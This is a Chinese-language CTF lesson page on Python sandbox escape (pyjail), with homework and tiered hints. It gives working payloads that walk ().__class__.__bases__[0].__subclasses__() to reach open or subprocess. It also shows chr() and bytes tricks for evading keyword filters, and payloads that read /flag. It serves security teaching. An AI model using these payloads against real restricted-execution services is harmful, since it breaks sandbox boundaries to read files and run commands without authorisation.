---
layout: page
title: "M103：沙箱逃逸 pyjail"
---

# M103 沙箱逃逸 pyjail

## 一、為什麼要學這一課

pyjail 是 CTF 中常見的 Python 沙箱逃逸題型：程式只允許執行受限的 Python 程式片段，目標是突破限制執行任意指令（如 `cat /flag`）。這類題考對 Python 物件模型、內建函式與類別屬性的理解，是理解語言沙箱邊界與「沒有絕對安全的 eval」的經典入門。

## 二、概念重點

1. 沙箱限制常見形式：封鎖 `import`、`open`、`eval`、`exec`、關鍵字字串（flag、system、subprocess）、內建函式。
2. Python 物件模型：一切皆物件，每個物件有 `__class__`，類別有 `__bases__`、`__subclasses__()`，可經由物件鏈找到危險類別。
3. 逃逸路徑：經由 `__class__` → `__bases__` → `__subclasses__()` 找到 `warnings.catch_warnings`、`linecache`、`site` 等模組，進而取得 `os`、`subprocess` 或 `open`。
4. f-string / 格式字串逃逸：`{self.__class__...}` 在 f-string 裡可存取物件屬性。
5. 字元繞過：封鎖字串時可用 `chr()` 建立、用 bytes、用十六進位、用變數拼湊。
6. 無 import 取得 os：`().__class__.__bases__[0].__subclasses__()` 遍歷所有載入類別，找到可讀取檔案的路徑。

## 三、實作步驟

### 步驟 1：探究沙箱可用物件

在受限輸入處嘗試輸出物件屬性鏈：

```python
().__class__
().__class__.__bases__
().__class__.__bases__[0].__subclasses__()
```

觀察 `__subclasses__()` 回傳的長度，找出索引中可存取檔案或執行指令的類別。

### 步驟 2：尋找危險子類別

常見目標類別：
- `warnings.catch_warnings`：可搭配 `linecache` 讀檔。
- `site.Quitter`、`site._Printer`：間接取得 `os`。
- `subprocess.Popen`：直接執行指令。

範例取得 `open`：

```python
().__class__.__bases__[0].__subclasses__()[<index>].__init__.__globals__['__builtins__']['open']
```

### 步驟 3：封鎖關鍵字時的繞過

若封鎖 `flag`、`open`、`import`，可用 `chr()` 建字串：

```python
open = getattr(__builtins__, chr(111)+chr(112)+chr(101)+chr(110))
```

或用 bytes 解碼：`b'\x6f\x70\x65\x6e'.decode()`。f-string 裡可直接寫 `{().__class__...}`。

### 步驟 4：讀取 flag

一旦取得 `open` 或 `subprocess`，執行：

```python
open('/flag').read()
# 或
subprocess.Popen(['cat','/flag'], stdout=subprocess.PIPE).communicate()[0]
```

## 四、作業清單

1. 在受限輸入中印出 `().__class__.__bases__[0].__subclasses__()` 長度，並標示第幾個類別可讀檔案。
2. 不使用 `import`，取得內建 `open` 並讀取 `/flag`。
3. 當關鍵字 `flag`、`open`、`import` 被封鎖時，用 `chr()` 繞過並列出 flag 內容。
4. 在 f-string 僅允許格式輸出的環境中，透過 `{().__class__...}` 逃逸並讀檔。
5. 寫出一份 pyjail 常見逃逸路徑筆記，標註每個關鍵屬性的作用。

## 五、分級提示與答案

<details>
<summary>提示 1（溫和：方向指引）</summary>
Python 中一切皆物件，空元組 `()` 也有 `__class__`。經由 `__class__` → `__bases__` → `__subclasses__()` 可以遍歷目前載入的所有類別，其中有些能讀檔或執行指令。
</details>

<details>
<summary>提示 2（中等：具體技巧）</summary>
`().__class__.__bases__[0].__subclasses__()` 列出所有子類別，逐一檢查 index。若關鍵字被ban，用 `chr(102)+chr(108)+chr(97)+chr(103)` 拼出 `flag`，或用 bytes `b'...'.decode()` 繞過。
</details>

<details>
<summary>提示 3（直接：關鍵物件）</summary>
常見可讀檔的路徑：`().__class__.__bases__[0].__subclasses__()[<index>].__init__.__globals__['__builtins__']['open']`。取得後用 `open('/flag').read()` 即可。f-string 可直接寫 `{().__class__.__bases__[0].__subclasses__()[...]}`。
</details>
